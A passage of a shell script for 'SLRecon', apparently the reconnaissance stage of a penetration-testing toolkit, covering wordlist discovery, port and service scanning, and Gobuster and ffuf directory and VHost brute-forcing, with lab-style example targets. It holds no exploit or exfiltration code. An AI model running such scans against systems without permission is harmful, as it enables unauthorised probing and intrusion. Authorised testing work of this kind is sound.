#!/bin/sh
# SLRecon — Automated Reconnaissance Pipeline (SeaLion)
# POSIX-compatible, runs on target or attacker machine
#
# Usage: slrecon.sh <target> [OPTIONS]
#   -o           Keep output when run standalone (slrecon_<target>/)
#   -l           Upload report to SeaLion loot
#   -s           Silent — no terminal output
#   -L <ip>      SeaLion server IP
#   --fast       Quick scan (top ports + basic web)
#   --gentle     Low-noise scan (slow rate, no logins, no intrusive checks)
#   --phase <p>  Run single phase: ports, web, services, report
#   --no-ping    Force -Pn on all nmap scans
#   -h           Help
#
# Dentro SeaLion ogni scansione viene salvata in recon/<id>/ (meta.json,
# events.ndjson, raw/) tramite l'helper lib/recon.py ed è visibile su SLWeb.
# Scaricato da solo (curl .../slrecon) lo script funziona senza quell'archivio.

# ── Config ───────────────────────────────────────────────────

# Cerca una wordlist nel filesystem: variabili d'ambiente, percorsi tipici
# dei pacchetti (Kali/Parrot), clone git in /opt o home, locate e find con
# profondità limitata. Stampa il path trovato (stringa vuota se assente).
_find_wordlist() {
  _fwl_target="$1"
  [ -f "$_fwl_target" ] && { printf '%s\n' "$_fwl_target"; return 0; }

  # porzione relativa SecLists (es. Discovery/Web-Content/common.txt)
  _fwl_rel=""
  for _m in Discovery Passwords Usernames Fuzzing Web-Shells Miscellaneous; do
    case "$_fwl_target" in
      *"$_m/"*) _fwl_rel="$_m/${_fwl_target#*"$_m/"}"; break ;;
    esac
  done
  _fwl_name="${_fwl_target##*/}"

  # 1. radici candidate: join con la porzione relativa, poi per basename
  for _base in ${SECLISTS_PATH:-} ${SEALION_WORDLISTS:-} \
      /usr/share/seclists /usr/share/wordlists/seclists \
      /usr/share/wordlists/SecLists /usr/share/SecLists \
      /usr/local/share/seclists /usr/local/share/SecLists \
      /opt/SecLists /opt/seclists "$HOME/SecLists" "$HOME/seclists"; do
    [ -n "$_base" ] && [ -d "$_base" ] || continue
    if [ -n "$_fwl_rel" ] && [ -f "$_base/$_fwl_rel" ]; then
      printf '%s\n' "$_base/$_fwl_rel"; return 0
    fi
    if [ -f "$_base/$_fwl_name" ]; then
      printf '%s\n' "$_base/$_fwl_name"; return 0
    fi
  done

  # 2. directory wordlist generiche (rockyou, dirb, john, ...)
  for _dir in /usr/share/wordlists /usr/share/dirb/wordlists \
              /usr/share/dirbuster /usr/share/john /usr/local/share/wordlists; do
    if [ -f "$_dir/$_fwl_name" ]; then
      printf '%s\n' "$_dir/$_fwl_name"; return 0
    fi
  done

  # 3. ricerca ricorsiva nelle radici esistenti (layout non standard)
  for _base in ${SECLISTS_PATH:-} /usr/share/seclists /usr/share/wordlists \
               /opt/SecLists "$HOME/SecLists" "$HOME/seclists"; do
    [ -n "$_base" ] && [ -d "$_base" ] || continue
    _fwl_found=$(find "$_base" -type f -name "$_fwl_name" 2>/dev/null | head -n 1)
    if [ -n "$_fwl_found" ]; then
      printf '%s\n' "$_fwl_found"; return 0
    fi
  done

  # 4. locate (database mlocate/plocate), verificando il basename esatto
  if command -v locate >/dev/null 2>&1; then
    _fwl_found=$(locate -b "\\$_fwl_name" 2>/dev/null | while IFS= read -r _p; do
      [ "${_p##*/}" = "$_fwl_name" ] && [ -f "$_p" ] && { printf '%s\n' "$_p"; break; }
    done | head -n 1)
    if [ -n "$_fwl_found" ]; then
      printf '%s\n' "$_fwl_found"; return 0
    fi
  fi

  # 5. find di fallback sulle radici comuni (profondità limitata)
  _fwl_found=$(find /usr/share /usr/local/share /opt -maxdepth 8 -type f \
    -name "$_fwl_name" 2>/dev/null | head -n 1)
  [ -n "$_fwl_found" ] && printf '%s\n' "$_fwl_found"
  return 0
}

TARGET=""
OUTDIR=""
SAVE=0
LOOT=0
SILENT=0
LHOST="${LHOST:-}"
FAST=0
MEDIUM=0
GENTLE=0
PHASE=""
NO_PING=0
COMPARE=0
SCAN_NAME=""
START_TIME=$(date +%s)
SERVICES_FILE=""
UDP_SERVICES_FILE=""
OPEN_TCP_PORTS=""
OPEN_UDP_PORTS=""
SCAN_DIR=""          # recon/<id> (vuoto se lo script gira da solo)
SCAN_CLOSED=0
REPORT_FILE=""
SECTION_FILE=""      # copia grezza della sezione corrente (web_80.txt, ...)
EV_TYPE="service_version"
EV_PORT=""
GOBUSTER_WORDLIST="${SLRECON_DIR_WORDLIST:-}"
[ -z "$GOBUSTER_WORDLIST" ] && GOBUSTER_WORDLIST=$(_find_wordlist "/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt")
# degrado automatico: se la lista media manca, ripiega sulla piccola
[ -z "$GOBUSTER_WORDLIST" ] && GOBUSTER_WORDLIST=$(_find_wordlist "/usr/share/seclists/Discovery/Web-Content/common.txt")
[ -z "$GOBUSTER_WORDLIST" ] && GOBUSTER_WORDLIST="/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt"
GOBUSTER_MEDIUM_WORDLIST="${SLRECON_MEDIUM_DIR_WORDLIST:-}"
[ -z "$GOBUSTER_MEDIUM_WORDLIST" ] && GOBUSTER_MEDIUM_WORDLIST=$(_find_wordlist "/usr/share/seclists/Discovery/Web-Content/common.txt")
[ -z "$GOBUSTER_MEDIUM_WORDLIST" ] && GOBUSTER_MEDIUM_WORDLIST="/usr/share/seclists/Discovery/Web-Content/common.txt"
# Dominio usato per il VHost fuzzing: su target IP va fornito esplicitamente
# (es. SLRECON_VHOST_DOMAIN=target.htb), altrimenti il VHost scan viene saltato.
VHOST_DOMAIN="${SLRECON_VHOST_DOMAIN:-}"
SUDO_READY=0
PRIV_CMD=""
SUDO_KEEPALIVE_PID=""
WORDLIST_COMPANION=0
WORDLIST_WORKER=0
WORDLIST_WORKER_RECS=""
WORDLIST_HTTP_PORTS=""
WORDLIST_COMPANION_DIR=""
_PW_TMP=""
_PW_WORKERS=""
_FG_TOOL_PID=""       # gobuster/ffuf avviati in background dallo shell principale

_stop_sudo_keepalive() {
  if [ -n "$SUDO_KEEPALIVE_PID" ] && kill -0 "$SUDO_KEEPALIVE_PID" 2>/dev/null; then
    kill "$SUDO_KEEPALIVE_PID" 2>/dev/null || true
    wait "$SUDO_KEEPALIVE_PID" 2>/dev/null || true
  fi
  SUDO_KEEPALIVE_PID=""
}

_SL_TMP=$(mktemp -d 2>/dev/null) || { echo "slrecon: mktemp fallito" >&2; exit 1; }

# I processi in background ignorano Ctrl+C: vanno fermati esplicitamente.
_stop_background() {
  if [ -n "$_RL_PID" ]; then
    kill -TERM "-$_RL_PID" 2>/dev/null || kill -TERM "$_RL_PID" 2>/dev/null || \
      $PRIV_CMD kill -TERM "$_RL_PID" 2>/dev/null
  fi
  if [ -n "$_FG_TOOL_PID" ]; then kill "$_FG_TOOL_PID" 2>/dev/null; fi
  if [ -n "$_PW_WORKERS" ]; then
    for _sb_pid in $_PW_WORKERS; do kill -TERM "$_sb_pid" 2>/dev/null; done
    for _sb_pid in $_PW_WORKERS; do wait "$_sb_pid" 2>/dev/null; done
    rm -rf "$_PW_TMP"
  fi
  # Il worker wordlist può essere in un altro terminale: si ferma da solo
  # quando trova il file "stop".
  if [ "$WORDLIST_COMPANION" -eq 1 ] && [ -d "$WORDLIST_COMPANION_DIR" ]; then
    : > "$WORDLIST_COMPANION_DIR/stop"
    _sb_wait=0
    while [ ! -f "$WORDLIST_COMPANION_DIR/done" ] && [ "$_sb_wait" -lt 8 ]; do
      sleep 1; _sb_wait=$((_sb_wait + 1))
    done
    [ -f "$WORDLIST_COMPANION_DIR/done" ] && rm -rf "$WORDLIST_COMPANION_DIR"
  fi
}

_cleanup() {
  _stop_sudo_keepalive
  _stop_background
  # Uscita prima della fine (Ctrl+C, terminale chiuso, errore): la scansione
  # non deve restare "running" su SLWeb.
  if [ "$WORDLIST_WORKER" -eq 0 ] && [ "$SCAN_CLOSED" -eq 0 ]; then
    _helper finish "$SCAN_DIR" error
  fi
  rm -rf "$_SL_TMP"
}
trap '_cleanup' 0
trap 'exit 129' HUP
trap 'exit 130' INT
trap 'exit 143' TERM

# ── Archivio recon/<id> ──────────────────────────────────────
_SL_HELPER="$(dirname "$(readlink -f "$0" 2>/dev/null || printf '%s' "$0")")/../lib/recon.py"
if ! command -v python3 >/dev/null 2>&1 || [ ! -f "$_SL_HELPER" ]; then
  _SL_HELPER=""
fi

# L'archivio è un'aggiunta: un suo errore non deve fermare la recon.
_helper() {
  [ -n "$SCAN_DIR" ] || return 0
  python3 "$_SL_HELPER" "$@" </dev/null 2>>"$_SL_TMP/helper.log"
}
_step() { _helper step "$SCAN_DIR" "$@"; }
# _ev <scan_type> <proto> <porta> <state> <titolo> [chiave=valore ...]
_ev() { _helper event "$SCAN_DIR" "$@"; }

# I comandi catturati con $(timeout ...) registrano riga di comando e stderr
# quando falliscono, così _rec può allegarli al warning.
timeout() {
  # Output su file, non sulla pipe di $(...): un figlio rimasto vivo dopo il
  # limite di tempo terrebbe aperta la pipe e bloccherebbe la scansione.
  # setsid: niente terminale, quindi nessun prompt di password in attesa.
  : > "$_SL_TMP/pid"
  command $_SETSID_W sh -c 'echo "$$" > "$0"; exec timeout "$@"' "$_SL_TMP/pid" "$@" \
    > "$_SL_TMP/stdout" 2> "$_SL_TMP/stderr"
  _to_rc=$?
  _kill_group "$(cat "$_SL_TMP/pid")"
  cat "$_SL_TMP/stdout"
  cat "$_SL_TMP/stderr" >&2
  if [ "$_to_rc" -ne 0 ]; then
    printf '%s' "timeout $*" > "$_SL_TMP/failed_cmd"
    tail -n 5 "$_SL_TMP/stderr" | tail -c 600 > "$_SL_TMP/failed_err"
  else
    : > "$_SL_TMP/failed_cmd"
  fi
  return "$_to_rc"
}

# Chiude i processi rimasti nel gruppo di un comando già terminato.
_kill_group() {
  [ -z "$1" ] || kill -KILL "-$1" 2>/dev/null || true
}
_SETSID=""; _SETSID_W=""
if command -v setsid >/dev/null 2>&1; then _SETSID="setsid"; _SETSID_W="setsid -w"; fi
_RL_PID=""

# ── Colors ───────────────────────────────────────────────────
R='\033[1;31m'
Y='\033[1;33m'
G='\033[1;32m'
C='\033[1;36m'
B='\033[1;34m'
W='\033[1;37m'
M='\033[1;35m'
N='\033[0m'

# ── Argument parsing ─────────────────────────────────────────
usage() {
  cat <<'USAGE'
SLRecon — Automated Reconnaissance Pipeline (SeaLion)

Usage: slrecon.sh <target> [OPTIONS]

Options:
  -o            Keep output in ./slrecon_<target>/ when run standalone
                (inside SeaLion every scan is always saved in recon/<id>/)
  -l            Upload report to SeaLion loot
  -s            Silent — suppress terminal output
  -L <ip>       SeaLion server IP (auto-detected if omitted)
  --fast        Quick scan: top 1000 ports + basic web enum
  --medium      Balanced scan: top 10000 ports, smaller wordlists, shorter checks
  --gentle      Low-noise scan: top 1000 TCP ports at 20 packets/s, light version
                detection, few read-only scripts, basic web. No logins,
                wordlists, vulnerability checks or UDP. Not invisible to an IDS
  --phase <p>   Run single phase: ports, web, services, report
  --name <n>    Label for the scan (default: target)
  --no-ping     Force -Pn on nmap (skip host discovery)
  --compare     Repeat the TCP scan with/without ping and ARP (3x traffic)
  -h            Show this help

Phases:
  ports         Port scan TCP (RustScan, fallback nmap) + UDP/NSE via nmap
  web           Web enumeration (dirs, vhosts, tech, WAF)
  services      Service-specific enum (SMB, FTP, SSH, DB, etc.)
  wordlists     Solo scansioni con wordlist (dirs, vhosts, wpscan, nikto, arjun)
  report        Generate report from existing scan data

Environment:
  SLRECON_VHOST_DOMAIN   Dominio per il VHost fuzzing quando il target è un IP
                         (es. SLRECON_VHOST_DOMAIN=target.htb); senza di esso
                         il VHost scan su target IP viene saltato
  SLRECON_DIR_WORDLIST   Wordlist directory scan (default: ricerca automatica)
  SLRECON_VHOST_WORDLIST Wordlist VHost scan (default: ricerca automatica)
  SECLISTS_PATH          Radice di un'installazione SecLists non standard
  SLRECON_SMB_USER / SLRECON_SMB_PASS / SLRECON_SMB_DOMAIN
                         Credenziali SMB (default: null session, poi guest)

Examples:
  ./slrecon.sh 10.129.14.128
  ./slrecon.sh 10.129.14.128 -o -l
  ./slrecon.sh 10.129.14.128 --fast
  ./slrecon.sh 10.129.14.128 --phase web
  ./slrecon.sh 10.129.14.128 --no-ping -o
  SLRECON_VHOST_DOMAIN=target.htb ./slrecon.sh 10.129.14.128
USAGE
  exit 0
}

while [ $# -gt 0 ]; do
  case "$1" in
    -h|--help) usage ;;
    -o) SAVE=1; shift ;;
    -l) LOOT=1; SAVE=1; shift ;;
    -s) SILENT=1; SAVE=1; shift ;;
    -L) shift; LHOST="$1"; shift ;;
    --fast) FAST=1; shift ;;
    --medium) MEDIUM=1; shift ;;
    --gentle) GENTLE=1; shift ;;
    --no-ping) NO_PING=1; shift ;;
    --compare) COMPARE=1; shift ;;
    --phase) shift; PHASE="$1"; shift ;;
    --name) shift; SCAN_NAME="$1"; shift ;;
    --scan-dir) shift; SCAN_DIR="$1"; shift ;;
    --wordlist-worker) WORDLIST_WORKER=1; shift; WORDLIST_WORKER_RECS="$1"; shift ;;
    --wordlist-http-ports) shift; WORDLIST_HTTP_PORTS="$1"; shift ;;
    -*)
      _flags=$(echo "$1" | sed 's/^-//')
      shift
      case "$_flags" in *o*) SAVE=1 ;; esac
      case "$_flags" in *l*) LOOT=1; SAVE=1 ;; esac
      case "$_flags" in *s*) SILENT=1; SAVE=1 ;; esac
      ;;
    *)
      if [ -z "$TARGET" ]; then
        TARGET="$1"
      fi
      shift
      ;;
  esac
done

if [ -z "$TARGET" ]; then
  echo "Usage: slrecon.sh <target> [OPTIONS]"
  echo "Run slrecon.sh -h for help"
  exit 1
fi

# --gentle è --fast senza le parti rumorose; prevale sugli altri profili.
if [ "$GENTLE" -eq 1 ]; then
  FAST=1; MEDIUM=0; COMPARE=0
  case "$PHASE" in
    services|wordlists) echo "--gentle does not run the '$PHASE' phase (logins/wordlists)"; exit 1 ;;
  esac
fi

# ── Target type ──────────────────────────────────────────────
# Il VHost fuzzing (Host: FUZZ.<dominio>) è inutile contro un IP: in quel
# caso serve un dominio esplicito via SLRECON_VHOST_DOMAIN (es. target.htb).
TARGET_IS_IP=0
case "$TARGET" in
  *:*) TARGET_IS_IP=1 ;;  # IPv6
  *.*.*.*)
    case "$TARGET" in
      *[!0-9.]*) TARGET_IS_IP=0 ;;  # contiene lettere → hostname
      *) TARGET_IS_IP=1 ;;          # IPv4
    esac
    ;;
esac
[ -z "$VHOST_DOMAIN" ] && VHOST_DOMAIN="$TARGET"

case "$PHASE" in
  ""|ports|web|services|wordlists|report) ;;
  *) echo "Unknown phase: $PHASE (use: ports, web, services, wordlists, report)"; exit 1 ;;
esac

# ── Output engine ────────────────────────────────────────────
_strip_colors() { sed 's/\x1b\[[0-9;]*m//g'; }

# Terminale (salvo -s), report e file grezzo della sezione corrente.
_out() {
  [ "$SILENT" -eq 1 ] || printf "$1\n" "$2"
  [ -z "$REPORT_FILE" ] || printf "$1\n" "$2" | _strip_colors >> "$REPORT_FILE"
  [ -z "$SECTION_FILE" ] || printf "$1\n" "$2" | _strip_colors >> "$SECTION_FILE"
}
emit()     { _out "%s" "$1"; }
emit_raw() { _out "%b" "$1"; }

section() {
  # "FTP (21)" → gli eventi che seguono riguardano la porta 21
  case "$1" in
    *"("[0-9]*")") EV_PORT=${1##*"("}; EV_PORT=${EV_PORT%")"} ;;
  esac
  emit_raw ""
  emit_raw "${C}═══════════════════════════════════════════════${N}"
  emit_raw "${C}  [$(_total_clock)] $1${N}"
  emit_raw "${C}═══════════════════════════════════════════════${N}"
  emit_raw ""
}

_total_clock() {
  _tc_now=$(date +%s)
  _tc_total=$((_tc_now - START_TIME))
  _tc_h=$((_tc_total / 3600))
  _tc_m=$(((_tc_total % 3600) / 60))
  _tc_s=$((_tc_total % 60))
  printf "T+%02d:%02d:%02d" "$_tc_h" "$_tc_m" "$_tc_s"
}

hi()   { emit_raw "${R}[$(_total_clock)] [!] $1${N}"; }
warn() { emit_raw "${Y}[$(_total_clock)] [*] $1${N}"; }
info() { emit_raw "${G}[$(_total_clock)] [+] $1${N}"; }
phase_hdr() { emit_raw "\n${M}[$(_total_clock)] ══ PHASE: $1 ══${N}\n"; }

_has() { command -v "$1" >/dev/null 2>&1; }

# Copy a command stream to an optional result file while always preserving
# terminal output.  Passing an empty path directly to `tee -a` creates a bogus
# empty filename argument, so the no-save path uses a line-buffered `cat`.
_save_stream() {
  if [ -n "$1" ]; then
    stdbuf -oL tee -a "$1"
  else
    stdbuf -oL cat
  fi
}

_run_logged() {
  _rl_label="$1"
  _rl_capture="$2"
  shift 2
  _rl_output="$_SL_TMP/run_output"
  : > "$_rl_output"
  # Il comando scrive su file e tail lo mostra finché il processo è vivo: se un
  # suo figlio resta appeso, la scansione prosegue comunque.
  # `command`: il binario, non la funzione timeout() qui sopra.
  _rl_setsid=""
  [ "$1" = "timeout" ] && _rl_setsid="$_SETSID"
  command $_rl_setsid "$@" > "$_rl_output" 2>&1 &
  _RL_PID=$!
  tail -n +1 -s 0.2 -f --pid="$_RL_PID" "$_rl_output" 2>/dev/null | \
    _save_stream "$_rl_capture" | while IFS= read -r _rl_line; do
      emit "$_rl_line"
    done &
  _rl_view=$!
  # In attesa con `wait`, così un segnale viene gestito subito.
  wait "$_RL_PID"
  _rl_status=$?
  wait "$_rl_view"
  [ -z "$_rl_setsid" ] || _kill_group "$_RL_PID"
  _RL_PID=""
  if [ "$_rl_status" -ne 0 ]; then
    printf '%s' "$*" > "$_SL_TMP/failed_cmd"
    grep -v '^[[:space:]]*$' "$_SL_TMP/run_output" | tail -n 5 | tail -c 600 > "$_SL_TMP/failed_err"
  fi
  if [ "$_rl_status" -eq 124 ] || [ "$_rl_status" -eq 137 ]; then
    warn "$_rl_label timed out"
    _rec "[WARN] $_rl_label timed out"
  elif [ "$_rl_status" -ne 0 ]; then
    warn "$_rl_label failed (exit $_rl_status)"
    _rec "[WARN] $_rl_label failed (exit $_rl_status)"
  fi
  return "$_rl_status"
}

_elapsed() {
  _now=$(date +%s)
  _diff=$((_now - START_TIME))
  _min=$((_diff / 60))
  _sec=$((_diff % 60))
  printf "%dm%ds" "$_min" "$_sec"
}

_prepare_privileges() {
  if [ "$(id -u)" -eq 0 ]; then
    SUDO_READY=1
    PRIV_CMD=""
    info "Privileged scans available (running as root)"
    return
  fi
  if [ "$FAST" -eq 1 ]; then
    info "$([ "$GENTLE" -eq 1 ] && echo GENTLE || echo FAST) profile: root not requested (TCP connect scan)"
    return
  fi
  if ! _has sudo; then
    warn "sudo not installed — privileged scan steps will be skipped"
    return
  fi
  if [ ! -t 0 ]; then
    warn "No interactive terminal for sudo — privileged scan steps will be skipped"
    return
  fi

  info "Some scan steps require root; requesting sudo once..."
  if sudo -v; then
    SUDO_READY=1
    PRIV_CMD="sudo -n"
    # A FULL scan can outlive sudo's timestamp. Refresh the existing ticket
    # non-interactively so the later UDP phase does not ask again or fail.
    (
      while sudo -n -v >/dev/null 2>&1; do
        sleep 50
      done
    ) &
    SUDO_KEEPALIVE_PID=$!
    info "sudo authenticated — privileged scan steps enabled"
  else
    warn "sudo authentication failed — privileged scan steps will be skipped"
  fi
}

_preflight_dependencies() {
  _pf_missing_core=""
  _pf_missing_optional=""
  for _pf_tool in curl nc timeout; do
    _has "$_pf_tool" || _pf_missing_core="$_pf_missing_core $_pf_tool"
  done
  if ! _has rustscan && ! _has nmap; then
    _pf_missing_core="$_pf_missing_core rustscan(o_nmap)"
  fi
  for _pf_tool in nmap gobuster feroxbuster ffuf wafw00f nikto arjun wpscan httrack ssh-audit dig dnsenum \
                  showmount enum4linux-ng smbmap smbclient ldapsearch rdp-sec-check \
                  mysql psql mongosh onesixtyone snmpwalk kerbrute smtp-user-enum; do
    _has "$_pf_tool" || _pf_missing_optional="$_pf_missing_optional $_pf_tool"
  done

  if [ -n "$_pf_missing_core" ]; then
    hi "Missing core tools:$_pf_missing_core"
    _rec "[WARN] Missing core tools:$_pf_missing_core"
  fi
  if [ -n "$_pf_missing_optional" ]; then
    warn "Optional coverage unavailable (missing):$_pf_missing_optional"
    _rec "[INFO] Optional tools not installed (reported again if required):$_pf_missing_optional"
  else
    info "Dependency preflight: all recon tools available"
  fi
}

# Run Gobuster without a time limit, stream every stdout/stderr update through
# the normal output engine, and let an interactive user stop it with Enter.
_run_gobuster_directory() {
  _gd_base="$1"
  _gd_port="$2"
  _gd_wordlist="${3:-$GOBUSTER_WORDLIST}"

  if ! _has gobuster; then
    warn "gobuster not installed — skipping directory scan"
    _rec "[WARN] Gobuster directory scan skipped (gobuster missing)"
    return
  fi
  if [ ! -f "$_gd_wordlist" ]; then
    warn "Gobuster wordlist not found: $_gd_wordlist"
    _rec "[WARN] Gobuster directory scan skipped (wordlist missing: $_gd_wordlist)"
    return
  fi

  _gd_tmp=$(mktemp -d 2>/dev/null || echo "/tmp/.slrecon_gobuster_$$")
  if [ ! -d "$_gd_tmp" ]; then
    mkdir "$_gd_tmp" 2>/dev/null || {
      warn "Could not create Gobuster temporary directory"
      _rec "[WARN] Gobuster directory scan failed (temporary directory unavailable)"
      return
    }
  fi
  _gd_fifo="$_gd_tmp/output"
  _gd_stopped="$_gd_tmp/stopped"
  _gd_findings="$_gd_tmp/findings"
  if ! mkfifo "$_gd_fifo" 2>/dev/null; then
    warn "Could not create Gobuster output pipe"
    _rec "[WARN] Gobuster directory scan failed (output pipe unavailable)"
    rmdir "$_gd_tmp" 2>/dev/null || true
    return
  fi
  : > "$_gd_findings"

  _gd_cal_size=$(_calibrate "$_gd_base")
  set -- gobuster dir -u "$_gd_base" -w "$_gd_wordlist" -t 50
  if [ -n "$_gd_cal_size" ]; then
    set -- "$@" --exclude-length "$_gd_cal_size"
    info "Gobuster directory scan with $(basename "$_gd_wordlist") (auto-filter size: $_gd_cal_size)"
  else
    info "Gobuster directory scan with $(basename "$_gd_wordlist")"
  fi
  _gd_has_tty=0
  if [ -t 1 ] && [ -r /dev/tty ]; then
    _gd_has_tty=1
    info "No time limit — press ENTER to stop Gobuster"
  else
    info "No time limit"
  fi

  "$@" > "$_gd_fifo" 2>&1 &
  _gd_tool_pid=$!
  _FG_TOOL_PID=$_gd_tool_pid

  stdbuf -oL tr '\r' '\n' < "$_gd_fifo" | while IFS= read -r _gd_line || [ -n "$_gd_line" ]; do
    emit "$_gd_line"
    _gd_path=$(printf "%s\n" "$_gd_line" | sed -n 's/^\([^[:space:]]*\)[[:space:]]*(Status:.*/\1/p')
    if [ -n "$_gd_path" ]; then
      printf "%s\n" "$_gd_path" >> "$_gd_findings"
      _rec "[ENUM] Gobuster found on :$_gd_port → $_gd_path"
    fi
  done &
  _gd_output_pid=$!

  _gd_input_pid=""
  if [ "$_gd_has_tty" -eq 1 ]; then
    (
      if IFS= read -r _gd_key < /dev/tty; then
        : > "$_gd_stopped"
        kill -TERM "$_gd_tool_pid" 2>/dev/null || true
      fi
    ) &
    _gd_input_pid=$!
  else
    warn "No interactive TTY — Gobuster will run until it completes"
  fi

  _gd_elapsed=0
  while kill -0 "$_gd_tool_pid" 2>/dev/null; do
    sleep 1
    if kill -0 "$_gd_tool_pid" 2>/dev/null; then
      _gd_elapsed=$((_gd_elapsed + 1))
      if [ $((_gd_elapsed % 10)) -eq 0 ]; then
        _gd_count=$(wc -l < "$_gd_findings" 2>/dev/null || echo 0)
        if [ "$_gd_has_tty" -eq 1 ]; then
          info "Gobuster still running (${_gd_elapsed}s, $_gd_count results) — press ENTER to stop"
        else
          info "Gobuster still running (${_gd_elapsed}s, $_gd_count results)"
        fi
      fi
    fi
  done

  wait "$_gd_tool_pid"
  _gd_status=$?
  _FG_TOOL_PID=""
  wait "$_gd_output_pid" 2>/dev/null || true
  if [ -n "$_gd_input_pid" ]; then
    kill "$_gd_input_pid" 2>/dev/null || true
    wait "$_gd_input_pid" 2>/dev/null || true
  fi

  if [ -f "$_gd_stopped" ]; then
    warn "Gobuster stopped by user"
    _rec "[WARN] Gobuster directory scan stopped by user before wordlist completion"
  elif [ "$_gd_status" -eq 0 ]; then
    _gd_count=$(wc -l < "$_gd_findings" 2>/dev/null || echo 0)
    info "Gobuster directory scan completed ($_gd_count results)"
  else
    warn "Gobuster exited with status $_gd_status"
    _rec "[WARN] Gobuster directory scan failed (exit $_gd_status)"
  fi

  rm -f "$_gd_fifo" "$_gd_stopped" "$_gd_findings"
  rmdir "$_gd_tmp" 2>/dev/null || true
}

# Run ffuf VHost discovery until its wordlist ends or the user presses Enter.
_run_ffuf_vhost() {
  _vh_base="$1"
  _vh_port="$2"
  _vh_wordlist="$3"

  if ! _has ffuf; then
    warn "ffuf not installed — skipping VHost scan"
    _rec "[WARN] VHost scan skipped (ffuf missing)"
    return
  fi
  if [ ! -f "$_vh_wordlist" ]; then
    warn "VHost wordlist not found: $_vh_wordlist"
    _rec "[WARN] VHost scan skipped (wordlist missing: $_vh_wordlist)"
    return
  fi

  _vh_tmp=$(mktemp -d 2>/dev/null || echo "/tmp/.slrecon_vhost_$$")
  if [ ! -d "$_vh_tmp" ]; then
    mkdir "$_vh_tmp" 2>/dev/null || {
      warn "Could not create VHost temporary directory"
      _rec "[WARN] VHost scan failed (temporary directory unavailable)"
      return
    }
  fi
  _vh_fifo="$_vh_tmp/output"
  _vh_stopped="$_vh_tmp/stopped"
  _vh_findings="$_vh_tmp/findings"
  if ! mkfifo "$_vh_fifo" 2>/dev/null; then
    warn "Could not create VHost output pipe"
    _rec "[WARN] VHost scan failed (output pipe unavailable)"
    rmdir "$_vh_tmp" 2>/dev/null || true
    return
  fi
  : > "$_vh_findings"

  _vh_baseline_size=$(curl -sk -m 5 -H "Host: nonexistent.xyz" "$_vh_base/" 2>/dev/null | wc -c)
  info "ffuf VHost scan with $(basename "$_vh_wordlist") (filtering size: $_vh_baseline_size)"
  _vh_has_tty=0
  if [ -t 1 ] && [ -r /dev/tty ]; then
    _vh_has_tty=1
    info "No time limit — press ENTER to stop VHost scan and continue"
  else
    info "No time limit"
  fi

  ffuf -u "$_vh_base/" -H "Host: FUZZ.$VHOST_DOMAIN" -w "$_vh_wordlist" \
    -fs "$_vh_baseline_size" -mc 200,302,301,401,403 -t 50 -c -s \
    < /dev/null > "$_vh_fifo" 2>&1 &
  _vh_tool_pid=$!
  _FG_TOOL_PID=$_vh_tool_pid

  stdbuf -oL tr '\r' '\n' < "$_vh_fifo" | while IFS= read -r _vh_line || [ -n "$_vh_line" ]; do
    [ -n "$_vh_line" ] || continue
    emit "$_vh_line"
    _vh_clean=$(printf "%s\n" "$_vh_line" | _strip_colors)
    printf "%s\n" "$_vh_clean" >> "$_vh_findings"
    _rec "[ENUM] VHost found on :$_vh_port → $_vh_clean"
  done &
  _vh_output_pid=$!

  _vh_input_pid=""
  if [ "$_vh_has_tty" -eq 1 ]; then
    (
      if IFS= read -r _vh_key < /dev/tty; then
        : > "$_vh_stopped"
        kill -TERM "$_vh_tool_pid" 2>/dev/null || true
      fi
    ) &
    _vh_input_pid=$!
  else
    warn "No interactive TTY — VHost scan will run until it completes"
  fi

  _vh_elapsed=0
  while kill -0 "$_vh_tool_pid" 2>/dev/null; do
    sleep 1
    if kill -0 "$_vh_tool_pid" 2>/dev/null; then
      _vh_elapsed=$((_vh_elapsed + 1))
      if [ $((_vh_elapsed % 10)) -eq 0 ]; then
        _vh_count=$(wc -l < "$_vh_findings" 2>/dev/null || echo 0)
        if [ "$_vh_has_tty" -eq 1 ]; then
          info "VHost scan still running (${_vh_elapsed}s, $_vh_count results) — press ENTER to continue"
        else
          info "VHost scan still running (${_vh_elapsed}s, $_vh_count results)"
        fi
      fi
    fi
  done

  wait "$_vh_tool_pid"
  _vh_status=$?
  _FG_TOOL_PID=""
  wait "$_vh_output_pid" 2>/dev/null || true
  if [ -n "$_vh_input_pid" ]; then
    kill "$_vh_input_pid" 2>/dev/null || true
    wait "$_vh_input_pid" 2>/dev/null || true
  fi

  if [ -f "$_vh_stopped" ]; then
    warn "VHost scan stopped by user — continuing recon"
    _rec "[WARN] VHost scan stopped by user before wordlist completion"
  elif [ "$_vh_status" -eq 0 ]; then
    _vh_count=$(wc -l < "$_vh_findings" 2>/dev/null || echo 0)
    info "VHost scan completed ($_vh_count results)"
  else
    warn "VHost scan exited with status $_vh_status"
    _rec "[WARN] VHost scan failed (exit $_vh_status)"
  fi

  rm -f "$_vh_fifo" "$_vh_stopped" "$_vh_findings"
  rmdir "$_vh_tmp" 2>/dev/null || true
}

# Start one wordlist tool in the background. Each tool gets its own FIFO so its
# process can be stopped cleanly, while tagged lines are emitted immediately by
# independent readers into the same terminal/report stream.
_start_parallel_wordlist_job() {
  _pwj_key="$1"
  _pwj_label="$2"
  _pwj_port="$3"
  _pwj_capture="$4"
  shift 4

  _pwj_fifo="$_PW_TMP/${_pwj_key}.fifo"
  _pwj_status_file="$_PW_TMP/${_pwj_key}.status"
  printf "%s\n" "$_pwj_label" > "$_PW_TMP/${_pwj_key}.label"
  printf "%s" "$*" > "$_PW_TMP/${_pwj_key}.cmd"
  if ! mkfifo "$_pwj_fifo" 2>/dev/null; then
    warn "Could not create output pipe for $_pwj_label"
    _rec "[WARN] $_pwj_label could not start (output pipe unavailable)"
    return 1
  fi
  [ -n "$_pwj_capture" ] && : > "$_pwj_capture"

  (
    _pwj_child=""
    _pwj_has_group=0
    _pwj_stop_child() {
      if [ -n "$_pwj_child" ] && kill -0 "$_pwj_child" 2>/dev/null; then
        if [ "$_pwj_has_group" -eq 1 ]; then
          kill -TERM "-$_pwj_child" 2>/dev/null || true
        else
          kill -TERM "$_pwj_child" 2>/dev/null || true
        fi
        sleep 1
        if [ "$_pwj_has_group" -eq 1 ]; then
          kill -KILL "-$_pwj_child" 2>/dev/null || true
        else
          kill -KILL "$_pwj_child" 2>/dev/null || true
        fi
        wait "$_pwj_child" 2>/dev/null || true
      fi
